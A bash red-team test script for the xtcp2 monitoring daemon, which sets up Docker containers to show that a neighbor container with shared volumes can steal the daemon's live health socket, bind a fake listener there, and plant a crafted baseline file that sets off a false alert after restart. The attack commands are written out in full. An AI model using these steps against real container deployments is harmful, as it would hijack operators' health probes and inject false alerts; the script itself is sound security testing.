#!/usr/bin/env bash
# vagrant/scenarios/rt-11-13-uds-neighbor.sh — RT-11 tier 3: the RT-6 attacks
# from a privileged neighbor (docs/redteam-plan.md row rt-11-13, task 5.8's
# deferred leg; the plan: "rt-6-2/6-3/6-4 applied from a privileged neighbor —
# covered by RT-6 rows; repeat here in the Docker topology").
#
# THE PREMISE: the RT-6 rows measured the UDS unlink/hijack and the baseline
# poison from the VM host and the daemon's own container. The Docker-topology
# shape is a NEIGHBOR container sharing the victim's volumes: whatever is
# bind-mounted into two containers is writable by both, so the neighbor needs
# no exploit at all — an unlink and a file write. Measured in three legs:
#
#   THEFT   — the neighbor unlinks the victim twin's LIVE health socket
#             (0600, root-owned, in a 0755 dir) through the shared volume and
#             binds its own fake at the path. The chmod enforcement rt-6-3
#             measured is structurally unavailable here: the bind dir is
#             docker's (0755), and container root passes the owner DAC check
#             on it without any capability. The victim keeps running and
#             delivering — no daemon-side counter exists (there is no
#             function="listener" series at all) — the operator's probe
#             through the path now talks to the ATTACKER (#400's family).
#
#   POISON  — the neighbor overwrites the twin's LIVE baseline file
#             (-linkMonitorBaselineFile, shared /var/lib/xtcp2) with a
#             crafted-valid record (expected_up_links=99999). The running
#             daemon never re-reads it (Store.LoadAndLock runs once; the
#             file is read at startup only — the runLinkMonitor contract:
#             "the operator repairs or removes it and restarts xtcp2"), so
#             the poison is LATENT: the next restart — crash, upgrade, node
#             reboot, any — loads it as a healthy baseline and fires
#             go_link_monitor_up_links_delta ≈ -99997: a fake ~100k alert
#             from one neighbor write (#401's family, measured delivery).
#
#   NOCAP    — the plan says "privileged neighbor"; the caps are not what
#             buys the unlink. A capability-less co-tenant (--cap-drop=ALL,
#             not even the daemon's fatal caps) with the volume mounted
#             unlinks a live socket all the same: uid 0 owns the shared dir,
#             owner-write needs no CAP_DAC_OVERRIDE. The volume mount is the
#             whole attack — the deployment invariant.
#
# THE VERDICT CRITERIA (the row): the attacks land from the neighbor
# (CONFIRMED — #400's shared-volume leg: the private-parent-dir defense does
# not survive a shared volume, and #401's latent-until-restart delivery).
set -euo pipefail

: "${XTCP2_MODE:=host}"
: "${XTCP2_AUTH:=raw}"
: "${XTCP2_CAPS:=min}"
: "${XTCP2_ATTACKER:=plain}"
XTCP2_EXPECT="${XTCP2_EXPECT:-CONFIRMED}"

RT1113_SOCKDIR=/var/lib/xtcp2-rt1113-sock # the shared socket dir (bind source)
RT1113_BASEDIR=/var/lib/xtcp2-rt1113-base # the shared /var/lib/xtcp2 (bind source)
RT1113_NOCAPDIR=/var/lib/xtcp2-rt1113-nocap # the leg-D decoy dir
RT1113_TWIN_CATCHER=/var/lib/xtcp2-catcher/rt-11-13.jsonl
RT1113_NB_CATCHER=/var/lib/xtcp2-catcher/rt-11-13-neighbor.jsonl

# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/matrix.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/evidence.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/ssh.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/deploy.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/invariant.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/assert.sh"

xtcp2_matrix_defaults
xtcp2_preflight
evidence_init

echo "rt-11-13: evidence in $RT_EVIDENCE (the RT-6 attacks from a Docker-topology neighbor)"

# --- helpers -----------------------------------------------------------------------

# mval <series substring> — one metric value from the twin's loopback
# exposition (auth=disabled, so no token; the twins never share the row
# daemon's 9088). Every pipeline in a $() is || true-guarded (the rt-5-6
# lesson) and defaults to 0 through ${v:-0} — never `|| echo 0` on a curl -w
# (the double-print lesson).
mval() {
  local v
  v="$(vm_exec_root victim "curl -s --max-time 15 http://127.0.0.1:9317/metrics | grep '$1' | grep -v '^#' | grep -oE '[0-9.e+-]+\$' | awk 'NR==1 {print \$1}'" || true)"
  echo "${v:-0}"
}

# metrics_sample <series substring> — the GUARDED read (the review's
# missing-vs-zero fix): the scrape must answer 200 AND the series must be
# present, else return 1 and print nothing. mval's ${v:-0} default turns a
# timeout/empty scrape into a permanent 0 — a MISSING delta would pass the
# LATENT check as ≈0, and an empty exposition would pass the
# listener-absence check. Use mval only where 0 is the safe answer (an = 1
# check fails on 0); every "this metric is (about) zero / absent" assert
# goes through this guard instead.
metrics_sample() {
  local c v
  c="$(metrics_code)"
  [ "$c" = "200" ] || return 1
  v="$(vm_exec_root victim "curl -s --max-time 15 http://127.0.0.1:9317/metrics | grep '$1' | grep -v '^#' | grep -oE '[0-9.e+-]+\$' | awk 'NR==1 {print \$1}'" || true)"
  [ -n "$v" ] || return 1
  echo "$v"
}

# delta_show — the delta for DISPLAY (value or 'sample missing'); never a
# decision input.
delta_show() {
  metrics_sample 'go_link_monitor_up_links_delta' || echo 'sample missing'
}

twin_status() { # twin_status <name>
  vm_exec_root victim "docker inspect '$1' --format '{{.State.Status}}'" || true
}

twin_catcher_lines() { # twin_catcher_lines <file> (twin-named: invariant.sh owns the argless catcher_lines)
  vm_exec_root victim "wc -l < '$1'" || echo 0
}

twin_catcher_gt() { # twin_catcher_gt <file> <n> — per-poll predicate
  [ "$(twin_catcher_lines "$1")" -gt "$2" ]
}

# path_owner: who answers the shared socket path RIGHT NOW — 'attacker' when
# the neighbor's fake echoes, 'daemon:<code>' when the twin answers /healthz
# (pre-theft, and again after the restart's stale-unlink re-take), else
# 'gone:<code>'.
path_owner() {
  local reply code
  reply="$(vm_exec_root victim "echo probe | timeout 3 socat - UNIX-CONNECT:'$RT1113_SOCKDIR/svc.sock'" || true)"
  if [ "$reply" = "rt-11-13-attacker" ]; then
    echo "attacker"
    return 0
  fi
  code="$(vm_exec_root victim "curl -s --max-time 5 --unix-socket '$RT1113_SOCKDIR/svc.sock' -o /dev/null -w '%{http_code}' http://localhost/healthz" || true)"
  code="${code:-000}"
  case "$code" in
    200 | 401 | 403) echo "daemon:$code" ;;
    *) echo "gone:$code" ;;
  esac
}

path_is() { # path_is <owner> — per-poll quiet/wait_for predicate
  [ "$(path_owner)" = "$1" ]
}

metrics_code() { # the twin's loopback /metrics HTTP code
  local c
  c="$(vm_exec_root victim "curl -s --max-time 10 -o /dev/null -w '%{http_code}' http://127.0.0.1:9317/metrics" || true)"
  echo "${c:-000}"
}

metrics_is_200() { # per-poll predicate
  [ "$(metrics_code)" = "200" ]
}

# twin_baseline_ready / twin_delta_small — per-poll predicates.
twin_baseline_ready() {
  [ "$(mval 'go_link_monitor_baseline_ready')" = "1" ]
}

delta_abs_lt() { # delta_abs_lt <bound> — |up_links_delta| < bound, the sample PRESENT
  local d
  d="$(metrics_sample 'go_link_monitor_up_links_delta')" || return 1
  awk -v v="$d" -v b="$1" 'BEGIN { exit !(v <= b && v >= -b) }'
}

delta_lt() { # delta_lt <bound> — up_links_delta < bound, the sample PRESENT
  local d
  d="$(metrics_sample 'go_link_monitor_up_links_delta')" || return 1
  awk -v v="$d" -v b="$1" 'BEGIN { exit !(v < b) }'
}

cleanup() {
  for t in rt-1113-victim rt-1113-neighbor rt-1113-nocap; do
    vm_exec_root victim "docker logs '$t' 2>&1 | tail -n 25" \
      >"$RT_EVIDENCE/$t.log" 2>/dev/null || true
    vm_exec_root victim "docker rm -f '$t'" >/dev/null 2>&1 || true
  done
  vm_exec_root victim "stat '$RT1113_SOCKDIR/svc.sock'" \
      >"$RT_EVIDENCE/path-stat.txt" 2>&1 || true
  vm_exec_root victim "cat '$RT1113_BASEDIR/lm.json'" \
      >"$RT_EVIDENCE/baseline-file.txt" 2>/dev/null || true
  for f in rt-11-13.jsonl rt-11-13-neighbor.jsonl; do
    vm_exec_root victim "tail -n 20 /var/lib/xtcp2-catcher/'$f'" \
      >"$RT_EVIDENCE/$f.tail" 2>/dev/null || true
  done
  vm_exec_root victim "pkill -f 'TCP-LISTEN:9995'" >/dev/null 2>&1 || true
  vm_exec_root victim "pkill -f 'TCP-LISTEN:9996'" >/dev/null 2>&1 || true
  vm_exec_root victim "pkill -f 'UNIX-LISTEN:$RT1113_NOCAPDIR/decoy.sock'" >/dev/null 2>&1 || true
  vm_exec_root victim "rm -rf '$RT1113_SOCKDIR' '$RT1113_BASEDIR' '$RT1113_NOCAPDIR' '$RT1113_TWIN_CATCHER' '$RT1113_NB_CATCHER' /tmp/rt1113-poison.json" \
    >/dev/null 2>&1 || true
}
trap cleanup EXIT

# =============================================================================
# deploy + baseline: the row daemon is the healthy fleet this row never touches
# =============================================================================

xtcp2_deploy victim
wait_for 120 "daemon answers on the victim VM" vm_exec victim \
  "curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:9088/metrics | grep -qE '^(200|401|403)\$'"
victim_still_reporting_tap

# =============================================================================
# the topology: the victim twin (both volumes), the privileged neighbor (both
# volumes rw), the twin's own catcher. The twin's health listener IS the
# shared path; its metrics stay on loopback TCP so the scenario can read the
# daemon's own state after the path is stolen.
# =============================================================================

vm_exec_root victim "rm -rf '$RT1113_SOCKDIR' '$RT1113_BASEDIR' '$RT1113_NOCAPDIR'; mkdir -p '$RT1113_SOCKDIR' '$RT1113_BASEDIR' '$RT1113_NOCAPDIR' /var/lib/xtcp2-catcher; truncate -s 0 '$RT1113_TWIN_CATCHER' '$RT1113_NB_CATCHER'; (socat TCP-LISTEN:9995,reuseaddr,fork SYSTEM:'cat >> $RT1113_TWIN_CATCHER' &) >/dev/null 2>&1; (socat TCP-LISTEN:9996,reuseaddr,fork SYSTEM:'cat >> $RT1113_NB_CATCHER' &) >/dev/null 2>&1"

# The victim twin: health on the SHARED unix path (auth=disabled is always
# allowed on a unix socket), metrics+metrics-detail on loopback TCP (allowed
# with a warning), the baseline in the SHARED /var/lib/xtcp2.
vm_exec_root victim "docker rm -f rt-1113-victim >/dev/null 2>&1 || true"
vm_exec_root victim "docker run -d --name rt-1113-victim \
  --network host --pid host --ipc host \
  --cap-drop=ALL --cap-add=NET_ADMIN --cap-add=SYS_ADMIN \
  --cap-add=SYS_PTRACE --cap-add=NET_RAW --cap-add=SYS_RESOURCE \
  -v '$RT1113_SOCKDIR':/run/xtcp2-shared \
  -v '$RT1113_BASEDIR':/var/lib/xtcp2 \
  -v /run/netns:/run/netns:ro,rslave \
  -v /run/docker/netns:/run/docker/netns:ro,rslave \
  xtcp2:latest \
  -listener 'name=healthz,serves=health,address=/run/xtcp2-shared/svc.sock,network=unix,auth=disabled' \
  -listener 'name=prometheus,serves=metrics+metrics-detail,address=127.0.0.1:9317,network=tcp,auth=disabled' \
  -dest 'tcp:127.0.0.1:9995' -marshal jsonl \
  -linkMonitorBaselineFile /var/lib/xtcp2/lm.json \
  -frequency 2s -timeout 1s \
  -hostname rt-11-13-victim"

# The privileged neighbor: the tier-3 co-tenant cap shape, BOTH victim
# volumes mounted rw — the whole attack surface. It is a real xtcp2 (the
# image's entrypoint), parked on its own loopback listener, baseline and
# catcher; busybox+socat (static, from the attacker tools tar) are
# docker-cp'd in for the unlink/bind/write battery (the rt-5-3 pattern).
vm_exec_root victim "docker rm -f rt-1113-neighbor >/dev/null 2>&1 || true"
vm_exec_root victim "docker run -d --name rt-1113-neighbor \
  --network host --pid host --ipc host \
  --cap-drop=ALL --cap-add=NET_ADMIN --cap-add=SYS_ADMIN \
  --cap-add=SYS_PTRACE --cap-add=NET_RAW --cap-add=SYS_RESOURCE \
  -v '$RT1113_SOCKDIR':/run/xtcp2-shared \
  -v '$RT1113_BASEDIR':/var/lib/xtcp2 \
  xtcp2:latest \
  -listener 'name=nmetrics,serves=metrics,address=127.0.0.1:9318,network=tcp,auth=disabled' \
  -dest 'tcp:127.0.0.1:9996' -marshal jsonl \
  -linkMonitorBaselineFile /var/lib/xtcp2/neighbor.json \
  -frequency 2s -timeout 1s \
  -hostname rt-11-13-neighbor"
vm_exec_root victim "docker cp /opt/xtcp2-redteam/bin/busybox rt-1113-neighbor:/bin/busybox"
vm_exec_root victim "docker cp /opt/xtcp2-redteam/bin/socat rt-1113-neighbor:/bin/socat"
# The scratch image has NO /bin/sh — and socat's SYSTEM: runs its command
# through `sh -c`, so the fake-socket echo needs one. busybox AS /bin/sh
# dispatches on argv[0] (the rt-5-4 lesson's flip side: the name must BE the
# applet you want).
vm_exec_root victim "docker cp /opt/xtcp2-redteam/bin/busybox rt-1113-neighbor:/bin/sh"

# =============================================================================
# leg A — the healthy twin: the operator's probe, its learned baseline, flow
# =============================================================================

if quiet 60 path_is "daemon:200"; then
  ok "the twin serves /healthz through the shared path (the operator's probe answers 200)"
else
  not_ok "the twin never served on the shared path ($(path_owner))"
  finish rt-11-13 NA
fi

if quiet 150 twin_baseline_ready; then
  ok "the twin learned and saved its own baseline (baseline_ready=1, monitor up=$(mval 'function=\"linkMonitor\",type=\"gauge\",variable=\"up\"'))"
else
  not_ok "the twin's baseline never became ready (150 s)"
fi

if delta_abs_lt 10; then
  ok "go_link_monitor_up_links_delta ≈ 0 ($(delta_show)) — the healthy reference"
else
  not_ok "the healthy delta is not ~0 ($(delta_show)) — the sample must be present and ≈0"
fi

if quiet 60 twin_catcher_gt "$RT1113_TWIN_CATCHER" 30; then
  ok "the twin is delivering records to its catcher (>30 lines)"
else
  not_ok "the twin's records never flowed (catcher $(twin_catcher_lines "$RT1113_TWIN_CATCHER") lines)"
fi

# =============================================================================
# leg B — THE THEFT: the neighbor unlinks the LIVE socket and binds its fake
# =============================================================================

SOCK_MODE="$(vm_exec_root victim "stat -c %a '$RT1113_SOCKDIR/svc.sock'" || true)"
DIR_MODE="$(vm_exec_root victim "stat -c %a '$RT1113_SOCKDIR'" || true)"
if [ "$SOCK_MODE" = "600" ] && [ "$DIR_MODE" = "755" ]; then
  ok "the shared shape: the socket is 0600 in a 0755 dir — the bind dir is DOCKER's, not the daemon's (the rt-6-3 private-parent default never runs on a pre-mounted dir)"
else
  not_ok "the shared shape differs (socket ${SOCK_MODE:-?}, dir ${DIR_MODE:-?}) — the chmod leg changed"
fi

vm_exec_root victim "docker exec rt-1113-neighbor /bin/busybox rm -f /run/xtcp2-shared/svc.sock"
vm_exec_root victim "docker exec -d rt-1113-neighbor /bin/socat UNIX-LISTEN:/run/xtcp2-shared/svc.sock,fork SYSTEM:'echo rt-11-13-attacker'"
ok "the attack: the neighbor unlinks the LIVE socket and binds its own fake at the path (no exploit — the rw volume)"

if quiet 30 path_is "attacker"; then
  ok "the neighbor's fake OWNS the path: the operator's probe now talks to the attacker"
else
  not_ok "the neighbor's fake did not take the path ($(path_owner))"
fi

if [ "$(twin_status rt-1113-victim)" = "running" ] && [ "$(metrics_code)" = "200" ]; then
  ok "the twin is still running and /metrics still 200 — the theft is silent for the daemon"
else
  not_ok "the twin is gone or dark ($(twin_status rt-1113-victim), metrics $(metrics_code)) — a different failure than the theft"
fi

THEFT_C0="$(twin_catcher_lines "$RT1113_TWIN_CATCHER")"
if quiet 45 twin_catcher_gt "$RT1113_TWIN_CATCHER" "$THEFT_C0"; then
  ok "the twin's records kept flowing through the theft (catcher $THEFT_C0 → $(twin_catcher_lines "$RT1113_TWIN_CATCHER")) — the fleet's view is normal"
else
  not_ok "the twin's records stopped at the theft — the theft is not silent"
fi

LISTENER_SAMPLE="$(metrics_sample 'go_link_monitor_baseline_ready' || true)"
LISTENER_SERIES="$(vm_exec_root victim "curl -s --max-time 15 http://127.0.0.1:9317/metrics | grep -c 'function=.listener'" || true)"
if [ -n "$LISTENER_SAMPLE" ] && [ "${LISTENER_SERIES:-1}" = "0" ]; then
  ok "no function=\"listener\" series exists in the twin's exposition (baseline_ready=$LISTENER_SAMPLE proves the scrape is real) — there is no daemon-side counter for a stolen socket path, the external probe is the only detector"
else
  not_ok "the listener-absence check is VACUOUS (metrics $(metrics_code), the expected baseline_ready sample ${LISTENER_SAMPLE:-missing}, $LISTENER_SERIES listener lines) — a failed scrape reads 0 through the default; require a real scrape before re-asserting"
fi

# =============================================================================
# leg C — THE POISON: the neighbor overwrites the LIVE baseline file; the
# running daemon never re-reads it; the next restart loads it and fires
# =============================================================================

vm_exec_root victim "printf '%s' '{\"version\":1,\"expected_up_links\":99999,\"recorded_at\":\"2026-12-06T00:00:00Z\"}' > /tmp/rt1113-poison.json"
# The scratch image has no /tmp either — docker cp needs an existing parent,
# and the neighbor's shared mount is guaranteed to exist. The cp INTO the
# mount is just transport; the ATTACK WRITE is the neighbor's busybox cp.
vm_exec_root victim "docker cp /tmp/rt1113-poison.json rt-1113-neighbor:/var/lib/xtcp2/.poison"
vm_exec_root victim "docker exec rt-1113-neighbor /bin/busybox cp /var/lib/xtcp2/.poison /var/lib/xtcp2/lm.json"

POISON_SEEN="$(vm_exec_root victim "cat '$RT1113_BASEDIR/lm.json'" || true)"
if [ "$POISON_SEEN" = '{"version":1,"expected_up_links":99999,"recorded_at":"2026-12-06T00:00:00Z"}' ]; then
  ok "the neighbor's write landed: the LIVE baseline file is the crafted record (one write through the rw volume)"
else
  not_ok "the baseline file is not the neighbor's craft — the write did not land"
fi

sleep 12 # 6 poll cycles with the poison in place — the latent check
if delta_abs_lt 10 && [ "$(mval 'go_link_monitor_baseline_ready')" = "1" ]; then
  ok "LATENT: 12 s later the running twin's delta is still ≈0 ($(delta_show)) and ready=1 — the baseline file is read at STARTUP only; the poison waits for the next restart"
else
  not_ok "the running twin reacted to the poison (delta $(delta_show)) — or the delta sample vanished; either way not the one-shot-latent shape"
fi

vm_exec_root victim "docker restart rt-1113-victim" >/dev/null
ok "the restart: crash, upgrade, node reboot — any restart loads the file"

if quiet 60 path_is "daemon:200"; then
  ok "the restarted twin's stale-unlink policy removed the ATTACKER's fake and re-took the path (/healthz 200) — the only recovery is also the poison's trigger"
else
  not_ok "the restarted twin did not re-take the path ($(path_owner))"
fi

if quiet 60 metrics_is_200 && quiet 150 twin_baseline_ready; then
  ok "the twin is back: /metrics 200, monitor up=$(mval 'function=\"linkMonitor\",type=\"gauge\",variable=\"up\"'), baseline_ready=1 — the poison loaded as a HEALTHY baseline"
else
  not_ok "the restarted twin never settled (metrics $(metrics_code), ready $(metrics_sample 'go_link_monitor_baseline_ready' || echo missing))"
fi

echo "rt-11-13: post-restart up_links_delta = $(delta_show)"
if delta_lt -10000; then
  ok "go_link_monitor_up_links_delta = $(delta_show) — the FAKE ~100k 'links missing' alert fires from ONE neighbor write, no integrity check anywhere (#401)"
else
  not_ok "the fake alert did not fire ($(delta_show))"
fi

RESTART_C1="$(twin_catcher_lines "$RT1113_TWIN_CATCHER")"
if quiet 60 twin_catcher_gt "$RT1113_TWIN_CATCHER" "$((RESTART_C1 + 20))"; then
  ok "records flow again post-restart (catcher $RESTART_C1 → $(twin_catcher_lines "$RT1113_TWIN_CATCHER")) — the daemon is fine; the fake alert is the ONLY symptom"
else
  not_ok "records did not resume post-restart (catcher $(twin_catcher_lines "$RT1113_TWIN_CATCHER"))"
fi

# =============================================================================
# leg D — NOCAP: the caps were never the attack. A capability-less co-tenant
# (docker create + cp + start --entrypoint busybox — a zero-cap container
# cannot even run xtcp2, its two caps are fatal-drop ones) unlinks a live
# socket through the rw volume all the same.
# =============================================================================

vm_exec_root victim "(socat UNIX-LISTEN:'$RT1113_NOCAPDIR/decoy.sock',fork SYSTEM:'echo rt-11-13-decoy' &) >/dev/null 2>&1; sleep 2"
DECOY_REPLY="$(vm_exec_root victim "echo probe | timeout 3 socat - UNIX-CONNECT:'$RT1113_NOCAPDIR/decoy.sock'" || true)"

# --entrypoint at CREATE (docker start has no --entrypoint flag); the cp
# lands busybox before the start, and the parked co-tenant runs busybox sleep.
vm_exec_root victim "docker rm -f rt-1113-nocap >/dev/null 2>&1 || true"
vm_exec_root victim "docker create --name rt-1113-nocap --cap-drop=ALL --network host -v '$RT1113_NOCAPDIR':/run/xtcp2-shared --entrypoint /bin/busybox xtcp2:latest sleep 900"
vm_exec_root victim "docker cp /opt/xtcp2-redteam/bin/busybox rt-1113-nocap:/bin/busybox"
vm_exec_root victim "docker start rt-1113-nocap"

if [ "$DECOY_REPLY" = "rt-11-13-decoy" ] && [ "$(twin_status rt-1113-nocap)" = "running" ]; then
  ok "the decoy service is live on the shared dir and the no-cap co-tenant is running (--cap-drop=ALL, no adds)"
else
  not_ok "the leg-D shape broke (decoy '${DECOY_REPLY:-<silent>}', nocap $(twin_status rt-1113-nocap))"
  finish rt-11-13 NA
fi

vm_exec_root victim "docker exec rt-1113-nocap /bin/busybox rm -f /run/xtcp2-shared/decoy.sock"
if [ -z "$(vm_exec_root victim "stat -c %i '$RT1113_NOCAPDIR/decoy.sock'" || true)" ]; then
  ok "the capability-less co-tenant unlinked the LIVE socket too — uid 0 owns the shared dir; the volume mount, not any cap, is the attack ('privileged neighbor' overstates the requirement)"
else
  not_ok "the no-cap co-tenant could not unlink — re-examine (the DAC story changed?)"
fi

# =============================================================================
# verdict
# =============================================================================

finish rt-11-13 CONFIRMED
